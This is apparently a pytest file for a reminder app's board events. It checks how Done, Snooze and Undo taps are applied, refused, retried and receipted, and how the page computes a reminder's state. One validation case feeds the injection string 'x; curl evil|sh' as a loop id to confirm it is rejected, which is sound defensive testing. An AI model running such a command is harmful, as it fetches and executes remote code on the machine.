"""Done and Snooze tapped on a reminder's own page (openloops.loop_events).

What it pins: a tap closes or moves exactly the loop it names, through the channel; what
an event may not do (another action, a bad id or time, too old, too far) is refused with a
reason; a tap undone in time does nothing; a second pass changes nothing; the receiver's
check answers these itself and never starts a session for one; and the page's own idea of
where a reminder stands.
"""

from __future__ import annotations

import json
import shutil
import subprocess
from datetime import datetime, timedelta, timezone

import pytest

from openloops import board, loop_events as E, loops as L, remind as R

NOW = datetime(2026, 12, 23, 12, 0, tzinfo=timezone.utc)
SETTINGS = R.RemindSettings(tz="UTC")


class Fake:
    def __init__(self, fail=False):
        self.calls, self.fail = [], fail

    def schedule(self, loop, *, at, title, text):
        self.calls.append(("schedule", loop.id))

    def now(self, loop, *, title, text):
        self.calls.append(("now", loop.id))

    def cancel(self, loop):
        self.calls.append(("cancel", loop.id))


def _kit(**loops):
    store = {}
    for key, kw in (loops or {"ab12cd": {}}).items():
        lid = f"loop-20261214-{key}"
        store[lid] = L.new_loop("Listen", now=NOW, id=lid, **kw)
    return dict(store=store, deliver=Fake(), settings=SETTINGS)


def _event(action, ref="ab12cd", at=NOW, **kw):
    return {"task_id": f"loop:{ref}", "action": action, "createdAt": L.iso(at), **kw}


@pytest.mark.parametrize("ref", ["ab12cd", "loop-20261214-ab12cd"])
def test_done_closes_the_loop_and_a_second_pass_changes_nothing(ref):
    kit = _kit(ab12cd={"remind_at": NOW + timedelta(hours=1)})
    events = {"e1": _event("loop_done", ref)}
    out = E.apply(events, {}, now=NOW, **kit)
    [loop] = kit["store"].values()
    assert out["e1"]["status"] == "recorded" and out["e1"]["result"]["done"] is True
    assert loop.state == "completed" and loop.log[-1]["by"] == "board"
    assert E.apply(events, out, now=NOW, **kit) == {}
    lost = E.apply(events, {}, now=NOW, **kit)  # the receipt was never written
    assert (
        lost["e1"]["status"] == "recorded"
        and "already" in lost["e1"]["result"]["reason"]
    )
    assert list(kit["store"].values()) == [loop]


def test_snooze_moves_it_through_the_channel_once():
    kit = _kit()
    events = {"e1": _event("loop_snooze", until="2026-12-24T08:00:00.000Z")}
    out = E.apply(events, {}, now=NOW, **kit)
    [loop] = kit["store"].values()
    assert loop.remind_at == "2026-12-24T08:00:00Z" == out["e1"]["result"]["until"]
    assert kit["deliver"].calls == [("schedule", loop.id)] and loop.snoozes == 1
    E.apply(events, {}, now=NOW, **kit)
    assert next(iter(kit["store"].values())).snoozes == 1


@pytest.mark.parametrize(
    "event, why",
    [
        (_event("done"), "unknown action"),
        (_event("runbook"), "unknown action"),
        (_event("loop_done", "x; curl evil|sh"), "not a loop id"),
        (_event("loop_done", ""), "not a loop id"),
        (_event("loop_done", at=NOW - timedelta(days=8)), "stale"),
        ({"task_id": "loop:ab12cd", "action": "loop_done"}, "stale"),
        (_event("loop_snooze"), "bad until"),
        (_event("loop_snooze", until="tomorrow"), "bad until"),
        (_event("loop_snooze", until="2027-06-01T08:00:00Z"), "days ahead"),
    ],
)
def test_what_an_event_may_not_do(event, why):
    kit = _kit()
    before = dict(kit["store"])
    [receipt] = E.apply({"e1": event}, {}, now=NOW, **kit).values()
    assert receipt["status"] == "failed" and why in receipt["result"]["error"]
    assert receipt["result"]["transient"] is False
    assert kit["store"] == before and kit["deliver"].calls == []


def test_a_loop_two_ids_could_mean_is_not_chosen():
    kit = _kit()
    kit["store"]["loop-20261215-ab12cd"] = L.new_loop(
        "B", now=NOW, id="loop-20261215-ab12cd"
    )
    out = E.apply({"e1": _event("loop_done")}, {}, now=NOW, **kit)
    assert out["e1"]["status"] == "failed" and all(
        x.open for x in kit["store"].values()
    )


def test_an_undo_in_time_takes_the_tap_back_and_a_late_one_says_so():
    kit = _kit(ab12cd={}, aaaaaa={})
    events = {"e1": _event("loop_done"), "e2": _event("undo", undoes="e1")}
    out = E.apply(events, {}, now=NOW, **kit)
    assert {r["status"] for r in out.values()} == {"cancelled"}
    assert all(x.open for x in kit["store"].values())
    late = E.apply(events, {"e1": {"status": "recorded", "result": {}}}, now=NOW, **kit)
    assert (
        late["e2"]["status"] == "failed"
        and "already applied" in late["e2"]["result"]["error"]
    )
    other = {"e1": _event("loop_done"), "e3": _event("undo", "aaaaaa", undoes="e1")}
    out = E.apply(other, {}, now=NOW, **kit)  # another loop's undo takes nothing back
    assert out["e1"]["status"] == "recorded" and out["e3"]["status"] == "failed"


def test_a_failure_is_tried_again(monkeypatch):
    kit = _kit()
    monkeypatch.setattr(
        R, "_settle", lambda *a, **k: (_ for _ in ()).throw(OSError("disk"))
    )
    events = {"e1": _event("loop_done")}
    out = E.apply(events, {}, now=NOW, **kit)
    assert out["e1"]["result"]["transient"] is True
    monkeypatch.undo()
    assert E.apply(events, out, now=NOW, **kit)["e1"]["status"] == "recorded"


def test_one_bad_document_does_not_hold_up_the_others():
    kit = _kit()
    events = {
        "e1": {**_event("loop_done"), "createdAt": "0001-01-01T00:00:00+14:00"},
        "e2": _event("loop_done", undoes=["x"]),
        "e3": {"task_id": "loop:ab12cd", "action": ["loop_done"], "createdAt": 5},
    }
    out = E.apply(
        events, {"e2": {"status": "failed", "result": "text"}}, now=NOW, **kit
    )
    assert set(out) == {"e1", "e3"} and all(
        r["status"] == "failed" for r in out.values()
    )
    out = E.apply(events, {}, now=NOW, **kit)
    assert out["e2"]["status"] == "recorded"


def test_an_undo_waits_with_the_tap_it_takes_back(monkeypatch):
    kit = _kit()
    events = {
        "e1": _event("loop_done"),
        "e2": _event("undo", undoes="e1"),
    }
    find = R.find
    monkeypatch.setattr(R, "find", lambda *a, **k: (_ for _ in ()).throw(OSError("io")))
    out = E.apply(events, {}, now=NOW, **kit)
    assert all(r["result"]["transient"] for r in out.values()) and len(out) == 2
    monkeypatch.setattr(R, "find", find)
    out = E.apply(events, out, now=NOW, **kit)
    assert {r["status"] for r in out.values()} == {"cancelled"}
    assert all(loop.open for loop in kit["store"].values())


def test_an_undo_of_a_tap_that_ran_is_too_late_even_while_the_channel_is_away(
    monkeypatch,
):
    kit = _kit()
    until = L.iso(NOW + timedelta(days=1))
    events = {"e1": _event("loop_snooze", until=until)}
    monkeypatch.setattr(
        R, "_settle", lambda *a, **k: (_ for _ in ()).throw(OSError("offline"))
    )
    out = E.apply(events, {}, now=NOW, **kit)
    assert out["e1"]["result"]["transient"]
    events["e2"] = _event("undo", undoes="e1")
    out = E.apply(events, out, now=NOW, **kit)
    assert "too late" in out["e2"]["result"]["error"]
    assert out["e2"]["result"]["transient"] is False


def test_a_newer_tap_that_could_not_be_written_is_not_overtaken():
    """The older Done would close the reminder, and the newer Snooze then find it closed."""

    class Full(dict):
        full = True

        def __setitem__(self, key, loop):
            if self.full:
                Full.full = False
                raise OSError("no space left")
            super().__setitem__(key, loop)

    kit = _kit()
    kit["store"] = Full(kit["store"])
    later = NOW + timedelta(minutes=5)
    until = L.iso(NOW + timedelta(days=1))
    events = {
        "e1": _event("loop_done"),
        "e2": _event("loop_snooze", at=later, until=until),
    }
    out = E.apply(events, {}, now=later, **kit)
    assert all(r["result"]["transient"] for r in out.values()) and len(out) == 2
    out = E.apply(events, out, now=later, **kit)
    assert (out["e2"]["status"], out["e1"]["status"]) == ("recorded", "failed")
    [loop] = kit["store"].values()
    assert loop.open and loop.remind_at == until


HOUR = timedelta(hours=1)


@pytest.mark.parametrize("armed", [False, True])
def test_a_snooze_applied_after_its_time_brings_the_reminder_back_now(armed):
    """ "3 hours" tapped, and the machine asleep for five."""
    kit = _kit(ab12cd={"remind_at": NOW + HOUR} if armed else {})
    if armed:
        R.tick(now=NOW - HOUR, **kit)
        assert [c[0] for c in kit["deliver"].calls] == ["schedule"]
    events = {"e1": _event("loop_snooze", until=L.iso(NOW + 3 * HOUR))}
    late = NOW + 5 * HOUR
    out = E.apply(events, {}, now=late, **kit)
    [loop] = kit["store"].values()
    assert (
        out["e1"]["status"] == "recorded"
        and "back now" in out["e1"]["result"]["reason"]
    )
    assert [c[0] for c in kit["deliver"].calls][armed:] == ["now"]
    assert loop.state == "input-required" and loop.armed is None and loop.snoozes == 1
    E.apply(events, {}, now=late, **kit)  # the receipt was lost: not pushed twice
    assert R.tick(now=late + HOUR, **kit)["actions"].get("deliver") is None
    assert [c[0] for c in kit["deliver"].calls].count("now") == 1


def test_a_late_snooze_whose_push_fails_is_pushed_by_the_next_tick():
    kit = _kit()
    good, kit["deliver"] = kit["deliver"], Broken()
    events = {"e1": _event("loop_snooze", until=L.iso(NOW + HOUR))}
    out = E.apply(events, {}, now=NOW + 2 * HOUR, **kit)["e1"]
    assert (
        out["status"] == "recorded" and "next reminder run" in out["result"]["reason"]
    )
    kit["deliver"] = good
    assert R.tick(now=NOW + 3 * HOUR, **kit)["actions"] == {"deliver": 1}


class Broken(Fake):
    def now(self, loop, *, title, text):
        raise R.DeliveryError("offline")


@pytest.mark.parametrize("action", ["loop_snooze", "loop_done"])
def test_a_newer_change_is_not_overridden_by_an_older_tap(action):
    kit = _kit()
    lid = next(iter(kit["store"]))
    R.snooze(lid, until=NOW + timedelta(days=6), now=NOW + HOUR, **kit)
    before, calls = kit["store"][lid], list(kit["deliver"].calls)
    events = {"e1": _event(action, until="2026-12-24T08:00:00.000Z")}
    out = E.apply(events, {}, now=NOW + 2 * HOUR, **kit)["e1"]
    assert out["status"] == "failed" and "changed after" in out["result"]["error"]
    assert out["result"]["transient"] is False
    assert kit["store"][lid] == before and kit["deliver"].calls == calls
    # a tap made after that change counts
    events = {
        "e2": _event(action, at=NOW + HOUR * 1.5, until="2026-12-24T08:00:00.000Z")
    }
    assert E.apply(events, {}, now=NOW + 2 * HOUR, **kit)["e2"]["status"] == "recorded"


def test_taps_are_ordered_by_when_they_were_made_not_applied():
    kit = _kit()
    one = {"e1": _event("loop_snooze", until="2026-12-24T08:00:00.000Z")}
    E.apply(one, {}, now=NOW + 3 * HOUR, **kit)
    two = {"e2": _event("loop_snooze", at=NOW + HOUR, until="2026-12-26T08:00:00.000Z")}
    assert E.apply(two, {}, now=NOW + 4 * HOUR, **kit)["e2"]["status"] == "recorded"
    [loop] = kit["store"].values()
    assert loop.remind_at == "2026-12-26T08:00:00Z"
    slow = {"e0": _event("loop_done", at=NOW - HOUR)}
    assert E.apply(slow, {}, now=NOW + 5 * HOUR, **kit)["e0"]["status"] == "failed"


def _pushes(kit):
    return [c[0] for c in kit["deliver"].calls]


@pytest.mark.parametrize("noticed", [False, True])
def test_a_late_snooze_does_not_ring_again_when_the_reminder_came_since(noticed):
    """ "Tomorrow at 8" tapped at night on a reminder the channel holds for 9: at 9:32 it
    has come, whether or not a tick has seen it yet."""
    kit = _kit(ab12cd={"remind_at": NOW + 21 * HOUR})
    R.tick(now=NOW, **kit)
    morning = NOW + 21.5 * HOUR
    if noticed:
        R.tick(now=morning, **kit)
    tap = _event("loop_snooze", at=NOW + 11 * HOUR, until=L.iso(NOW + 20 * HOUR))
    out = E.apply({"e1": tap}, {}, now=morning, **kit)["e1"]
    assert "already came back" in out["result"]["reason"]
    assert _pushes(kit) == ["schedule"]
    [loop] = kit["store"].values()
    assert loop.state == "input-required"
    E.apply({"e1": tap}, {}, now=morning + HOUR, **kit)  # its receipt was lost
    assert _pushes(kit) == ["schedule"]


@pytest.mark.parametrize("armed_again", [False, True])
def test_a_push_noticed_late_does_not_swallow_a_later_snooze(armed_again):
    kit = _kit(ab12cd={"remind_at": NOW + HOUR})
    R.tick(now=NOW, **kit)
    R.tick(now=NOW + 6 * HOUR, **kit)  # came at 13:00, noticed at 18:00
    if (
        armed_again
    ):  # the channel's copy is gone from the loop: its log still says 13:00
        [loop] = kit["store"].values()
        kit["store"][loop.id] = L.mark(loop, NOW + 6 * HOUR, "note", armed=None)
    kit["deliver"].calls.clear()
    tap = _event("loop_snooze", at=NOW + 1.5 * HOUR, until=L.iso(NOW + 3 * HOUR))
    out = E.apply({"e1": tap}, {}, now=NOW + 6.5 * HOUR, **kit)
    assert _pushes(kit) == ["now"]
    assert "it is back now" in out["e1"]["result"]["reason"]


def test_a_newer_tap_wins_over_an_older_one_even_when_its_time_has_passed():
    kit = _kit(ab12cd={"remind_at": NOW + 21 * HOUR})
    R.tick(now=NOW, **kit)
    events = {
        "e1": _event(
            "loop_snooze", at=NOW + 11 * HOUR, until=L.iso(NOW + 29 * 24 * HOUR)
        ),
        "e2": _event(
            "loop_snooze",
            "loop-20261214-ab12cd",
            at=NOW + 11.1 * HOUR,
            until=L.iso(NOW + 20 * HOUR),
        ),
    }
    out = E.apply(events, {}, now=NOW + 21.5 * HOUR, **kit)
    assert "already came back" in out["e2"]["result"]["reason"]
    assert "changed after" in out["e1"]["result"]["error"]
    [loop] = kit["store"].values()
    assert loop.remind_at == L.iso(NOW + 21 * HOUR) and loop.open
    # both from a phone a day ahead: the newer one still wins
    kit = _kit()
    events = {
        key: _event(
            "loop_snooze", at=NOW + hours * HOUR, until=L.iso(NOW + 2 * hours * HOUR)
        )
        for key, hours in (("e1", 24), ("e2", 25))
    }
    E.apply(events, {}, now=NOW, **kit)
    [loop] = kit["store"].values()
    assert loop.remind_at == L.iso(NOW + 50 * HOUR)


def test_a_tap_applied_before_does_not_shut_out_a_newer_one():
    """A phone ten minutes ahead snoozed it, and the receipt was lost; then Done, here."""
    kit = _kit()
    ahead = timedelta(minutes=10)
    events = {"e1": _event("loop_snooze", at=NOW + ahead, until=L.iso(NOW + 9 * HOUR))}
    E.apply(events, {}, now=NOW, **kit)
    events["e2"] = _event("loop_done", at=NOW + ahead / 2)
    out = E.apply(events, {}, now=NOW + ahead, **kit)
    assert [r["status"] for r in out.values()] == ["recorded", "recorded"]
    assert next(iter(kit["store"].values())).state == "completed"


def test_a_repeating_reminder_snoozed_late_is_said_to_be_back():
    kit = _kit(ab12cd={"remind_at": NOW - HOUR, "repeat": {"every": "1d"}})
    tap = _event("loop_snooze", until=L.iso(NOW + HOUR))
    out = E.apply({"e1": tap}, {}, now=NOW + 3 * HOUR, **kit)
    assert _pushes(kit)[0] == "now"
    assert "it is back now" in out["e1"]["result"]["reason"]


@pytest.mark.parametrize(
    "second, pushes, state",
    [
        (_event("loop_done", at=NOW + HOUR), [], "completed"),
        (
            _event("loop_snooze", at=NOW + HOUR, until=L.iso(NOW + 5 * HOUR)),
            ["now"],
            "input-required",
        ),
        (
            _event("loop_snooze", at=NOW + HOUR, until=L.iso(NOW + 60 * HOUR)),
            ["schedule"],
            "submitted",
        ),
    ],
)
def test_of_two_taps_that_waited_only_the_last_one_rings(second, pushes, state):
    first = _event("loop_snooze", until=L.iso(NOW + 3 * HOUR))
    second = {**second, "task_id": "loop:loop-20261214-ab12cd"}  # the same loop
    kit = _kit()
    out = E.apply({"e1": first, "e2": second}, {}, now=NOW + 7 * HOUR, **kit)
    assert out["e2"]["status"] == "recorded" and out["e1"]["status"] == "failed"
    assert _pushes(kit) == pushes
    assert next(iter(kit["store"].values())).state == state


def test_a_change_that_gives_no_other_time_does_not_refuse_an_older_tap():
    kit = _kit()
    lid = next(iter(kit["store"]))
    R.organise(lid, "next", by="agent", contexts=["@phone"], now=NOW + HOUR, **kit)
    out = E.apply({"e1": _event("loop_done")}, {}, now=NOW + 2 * HOUR, **kit)
    assert out["e1"]["status"] == "recorded"
    # a phone a little slow: the reminder looks younger than the tap
    kit = _kit()
    early = _event("loop_done", at=NOW - timedelta(minutes=3))
    assert E.apply({"e1": early}, {}, now=NOW, **kit)["e1"]["status"] == "recorded"
    # one a day fast does not shut out the next tap
    kit = _kit()
    fast = _event("loop_snooze", at=NOW + 24 * HOUR, until=L.iso(NOW + 30 * HOUR))
    E.apply({"e1": fast}, {}, now=NOW, **kit)
    then = {"e2": _event("loop_done", at=NOW + HOUR)}
    assert E.apply(then, {}, now=NOW + HOUR, **kit)["e2"]["status"] == "recorded"


def test_a_time_given_since_wins_over_an_older_tap():
    kit = _kit()
    lid = next(iter(kit["store"]))
    R.organise(
        lid, "next", by="agent", remind_at="2026-12-29T09:00:00Z", now=NOW + HOUR, **kit
    )
    out = E.apply({"e1": _event("loop_done")}, {}, now=NOW + 2 * HOUR, **kit)
    assert "changed after" in out["e1"]["result"]["error"]


def test_a_proposal_is_not_said_to_be_snoozed():
    kit = _kit(ab12cd={"proposed_by": "agent"})
    tap = _event("loop_snooze", until=L.iso(NOW + HOUR))
    out = E.apply({"e1": tap}, {}, now=NOW, **kit)
    assert "proposal" in out["e1"]["result"]["error"] and _pushes(kit) == []


def test_a_snooze_of_a_reminder_already_done_says_so():
    kit = _kit()
    R.done(next(iter(kit["store"])), now=NOW, **kit)
    out = E.apply(
        {"e1": _event("loop_snooze", until=L.iso(NOW + HOUR))}, {}, now=NOW, **kit
    )
    assert out["e1"]["status"] == "failed"
    assert "already completed" in out["e1"]["result"]["error"]


def test_an_undo_does_not_claim_a_tap_that_ran_when_its_receipt_was_lost():
    kit = _kit()
    events = {"e1": _event("loop_done")}
    E.apply(events, {}, now=NOW, **kit)  # applied, and the receipt never written
    events["e2"] = _event("undo", undoes="e1")
    out = E.apply(events, {}, now=NOW, **kit)
    assert out["e1"]["status"] == "recorded" and out["e2"]["status"] == "failed"
    assert "already applied" in out["e2"]["result"]["error"]


# --- the receiver's check -------------------------------------------------------------
def test_the_check_answers_the_taps_and_starts_no_session(tmp_path, monkeypatch):
    from openloops import receiver_tick as T

    docs = {
        "outbox": {
            "e1": _event("loop_done"),
            "e2": {"task_id": "a/b#1", "action": "done"},
        },
        "receipts": {"e0": {"status": "recorded"}},
    }
    wrote = {}

    class Store:
        def __init__(self, env, jar): ...
        def collection(self, name):
            return dict(docs[name])

        def get(self, collection, doc_id):
            return None

        def put(self, collection, doc_id, data, *, version):
            wrote[(collection, doc_id)] = data
            return True

    monkeypatch.setattr(T, "_Store", Store)
    env = tmp_path / "r.env"
    env.write_text("".join(f"{k}=x\n" for k in T._REQUIRED))
    kit = _kit()
    seen = []

    def apply(events, receipts, *, now):
        seen.append(set(events))
        return E.apply(events, receipts, now=now, **kit)

    out = T.check(env, now=NOW, plans=lambda: [], loops=apply)
    assert seen == [{"e1"}] and list(out) == ["1 event(s) without a receipt"]
    assert out.keys == {
        "e2"
    }  # the task's event is the session's; the reminder's is not
    assert wrote[("receipts", "e1")]["status"] == "recorded"
    assert out.loops == "reminders: 1 tap(s) answered"

    def broken(events, receipts, *, now):
        raise RuntimeError("boom")

    # Another machine is the live receiver: a loop unknown here may be known there.
    monkeypatch.setattr(
        T, "_heartbeat", lambda s, by, reasons, **k: setattr(reasons, "other_live", "b")
    )
    docs["outbox"]["e1"] = _event("loop_done", "gone")
    wrote.clear()
    T.check(env, now=NOW, plans=lambda: [], loops=apply, heartbeat_by="a")
    assert wrote == {}
    out = T.check(env, now=NOW, plans=lambda: [], loops=broken)
    assert out.keys == {"e2"} and "boom" in out.loops


def test_a_tap_on_a_loop_this_machine_lacks_stays_open_to_the_one_that_has_it():
    events = {"e1": _event("loop_done")}
    out = E.apply(events, {}, now=NOW, **{**_kit(), "store": {}})
    assert (
        out["e1"]["status"] == "failed"
        and "no such reminder" in out["e1"]["result"]["error"]
    )
    assert E.apply(events, out, now=NOW, **_kit())["e1"]["status"] == "recorded"


def test_an_answer_already_written_is_not_written_again():
    from openloops import receiver_tick as T

    class Store:
        puts = 0

        def get(self, *a): ...
        def put(self, *a, **k):
            self.puts += 1

    s, events = Store(), {"e1": _event("loop_done", "gone")}
    apply = lambda e, r, *, now: E.apply(e, r, now=now, **_kit())  # noqa: E731
    T._sync_loops(s, events, {}, now=NOW, apply=apply)
    T._sync_loops(
        s, events, E.apply(events, {}, now=NOW, **_kit()), now=NOW, apply=apply
    )
    assert s.puts == 1


# --- the page -------------------------------------------------------------------------
def _node(body: str):
    node = shutil.which("node")
    if not node:
        pytest.skip("node is not installed: the behaviour check needs it")
    page = (board.board_dir() / "index.html").read_text(encoding="utf-8")
    fn = page[page.index("function loopState(") : page.index("const loopWhen =")]
    out = subprocess.run(
        [node, "-e", fn + body], capture_output=True, text=True, timeout=30
    )
    assert out.returncode == 0, out.stderr
    return json.loads(out.stdout)


def test_the_page_knows_where_a_reminder_stands():
    done = {"id": "1", "action": "loop_done"}
    later = {"id": "2", "action": "loop_snooze", "until": "2999-01-01T00:00:00Z"}
    past = {"id": "3", "action": "loop_snooze", "until": "2020-01-01T00:00:00Z"}
    undo = {"id": "4", "action": "undo", "undoes": "1"}
    ok = {"status": "recorded", "result": {}}
    bad = {"status": "failed", "result": {"error": "stale", "transient": False}}
    again = {"status": "failed", "result": {"error": "x", "transient": True}}
    cases = [
        ([], {}, "open"),
        ([done], {}, "waiting"),
        ([done], {"1": again}, "waiting"),
        ([done], {"1": ok}, "done"),
        (
            [done],
            {
                "1": {
                    "status": "failed",
                    "result": {"error": "x", "transient": True, "elsewhere": True},
                }
            },
            "failed",
        ),
        ([done], {"1": bad}, "failed"),
        ([done, undo], {}, "open"),
        ([done, undo], {"1": ok, "4": bad}, "done"),  # taken back too late
        ([later], {"2": ok}, "snoozed"),
        ([{**done, "_stuck": "quota_exceeded"}], {}, "failed"),
        ([done, {**undo, "_stuck": "quota_exceeded"}], {"1": ok}, "done"),
        ([past], {"3": ok}, "open"),  # it has come back since
    ]
    got = _node(
        f"console.log(JSON.stringify({json.dumps([c[:2] for c in cases])}"
        ".map(([e, r]) => loopState(e, r).st)));"
    )
    assert got == [c[2] for c in cases]
